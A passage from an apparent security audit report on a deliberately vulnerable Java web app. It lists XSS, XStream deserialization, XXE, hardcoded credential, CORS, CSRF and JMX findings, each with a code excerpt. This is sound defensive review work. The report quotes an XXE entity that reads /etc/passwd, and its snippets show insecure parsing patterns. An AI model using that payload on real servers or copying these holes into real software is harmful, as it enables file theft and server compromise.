- **Explanation**: The `show` method retrieves the "xss" cookie value and returns it directly to the client via `@ResponseBody`. Combined with the `store` endpoint, this creates a Stored XSS vulnerability. An attacker can trick a victim into visiting the `/xss/stored/store` URL with a malicious payload, which sets the cookie. When the victim subsequently visits `/xss/stored/show`, the malicious script stored in the cookie is returned and executed in the victim's browser context.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure Deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The application uses XStream to deserialize XML data provided by the user via the `/xstream` endpoint. Crucially, it explicitly disables all security restrictions by adding `AnyTypePermission.ANY`. This allows the deserializer to instantiate any class available on the classpath. An attacker can craft a malicious XML payload that instantiates dangerous classes (such as `java.lang.Runtime`, `javax.script.ScriptEngineManager`, or other gadget chains) to execute arbitrary commands on the server, leading to full Remote Code Execution.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The application parses user-supplied XML input using `XMLReader` without disabling external entity processing or DTD loading. An attacker can inject a malicious XML payload containing an external entity reference (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read arbitrary files from the server or perform Server-Side Request Forgery (SSRF).

### [CRITICAL] XML External Entity (XXE) Injection in SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilder` from JDOM2 is used to parse user input without setting security features to disable external entities. This allows attackers to exploit XXE vulnerabilities to access local files or internal network resources.

### [CRITICAL] XML External Entity (XXE) Injection in SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `SAXReader` from dom4j is used to parse user input without disabling external entity processing. This is a classic XXE vulnerability allowing file disclosure and SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is used to create a parser that processes user input without disabling DTDs or external entities. This exposes the application to XXE attacks.

### [CRITICAL] XML External Entity (XXE) Injection in Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The Apache Commons Digester parses user input without disabling external entities. This allows attackers to inject malicious XML to read files or perform SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is used to parse user input without disabling DTDs or external entities. This is a standard XXE vulnerability.

### [CRITICAL] XML External Entity (XXE) Injection via XInclude in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The application enables XInclude processing (`setXIncludeAware(true)`) without disabling external entity resolution. Attackers can use XInclude directives to include external files or URLs, leading to file disclosure or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader via SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: An `XMLReader` obtained from a `SAXParser` is used to parse user input without disabling external entities. This allows XXE attacks.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` from dom4j is used to parse user input. Unless the underlying dom4j version is patched to disable entities by default (which is not guaranteed here and explicitly noted as vulnerable in comments), this is susceptible to XXE.

### [CRITICAL] XML External Entity (XXE) Injection in XMLBeam
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
        e.printStackTrace();
        return ResponseEntity.ok("error");
    }
}
```
- **Explanation**: The `UserPayload` interface uses `@XBRead` from XMLBeam to parse XML input. Older versions of XMLBeam (prior to 1.4.16) are vulnerable to XXE when parsing XML. The code does not configure the XMLBeam factory to disable external entities, leaving it vulnerable to XXE attacks if an older version is used or if the default configuration allows it.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection via Unsafe XML Parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application uses `XSSFWorkbook` to parse user-uploaded `.xlsx` files. Older versions of Apache POI (specifically versions prior to 3.15, as noted in the code comments) are vulnerable to XML External Entity (XXE) attacks because they do not disable external entity resolution by default in the underlying XML parser used for OOXML files. An attacker can upload a malicious `.xlsx` file containing crafted XML entities in the internal XML parts (e.g., `xl/sharedStrings.xml` or `[Content_Types].xml`). When the server parses this file, it may resolve external entities, leading to Server-Side Request Forgery (SSRF), disclosure of local files (e.g., `/etc/passwd`), or Denial of Service (DoS) via entity expansion.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via Vulnerable Dependency
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java`:36
- **CWE**: CWE-611
- **Evidence**:
```java
        StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The application uses the `com.monitorjbl.xlsx.StreamingReader` library to parse uploaded XLSX files. Older versions of this library (prior to 2.1.0) are vulnerable to XML External Entity (XXE) injection because they do not disable external entity processing in the underlying XML parser. An attacker can upload a malicious XLSX file containing crafted XML in `xl/workbook.xml` (or other internal XML parts) with external entity definitions. This can lead to Server-Side Request Forgery (SSRF), reading of local files, or Denial of Service (DoS). The code comment explicitly notes the vulnerability and the fix (updating the library), confirming the presence of this insecure dependency usage.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials in Source Code
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
                  .withUser("joychou").password("joychou123").roles("USER").and()
                  .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses in-memory authentication with hardcoded plaintext passwords for both a standard user and an administrator. This allows any attacker who gains access to the source code (or decompiles the application) to authenticate as an administrator, leading to complete compromise of the application's data and functionality.

### [HIGH] Insecure CORS Configuration with Credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:102`
- **CWE**: CWE-942
- **Evidence**:
```java
          configuration.setAllowCredentials(true);
```
- **Explanation**: The CORS configuration explicitly allows credentials (`setAllowCredentials(true)`) for specific origins. While the origins are whitelisted, enabling credentials in CORS configurations is inherently risky. If the whitelist is ever misconfigured, or if a subdomain takeover occurs on `joychou.org` or `test.joychou.me`, an attacker can perform cross-origin requests with the victim's cookies/session tokens, leading to account takeover or data theft. Additionally, `joychou.org` is added without a scheme (http/https), which may lead to ambiguous matching or unintended protocol acceptance depending on the Spring Security version and underlying servlet container behavior.

### [MEDIUM] CSRF Protection Disabled by Default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
      @Value("${joychou.security.csrf.enabled}")
      private Boolean csrfEnabled = false;
```
- **Explanation**: The CSRF protection is disabled by default (`csrfEnabled = false`). If the application is deployed without explicitly setting `joychou.security.csrf.enabled=true` in the configuration properties, all state-changing requests (POST, PUT, DELETE, etc.) will be vulnerable to Cross-Site Request Forgery (CSRF) attacks. An attacker could trick a logged-in user into performing unintended actions.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configuration Exposure
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```xml
   11      <jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element enables JMX-based configuration of Logback. This allows anyone with access to the JMX interface (which is often exposed on network ports or accessible via local tools) to dynamically change logging levels, appenders, and patterns at runtime. An attacker could use this to disable logging (anti-forensics), enable verbose debug logging to leak sensitive data (e.g., PII, credentials) into logs, or potentially cause resource exhaustion by flooding logs. Unless strictly necessary and properly secured with authentication and network restrictions, this feature should be removed from production configurations.
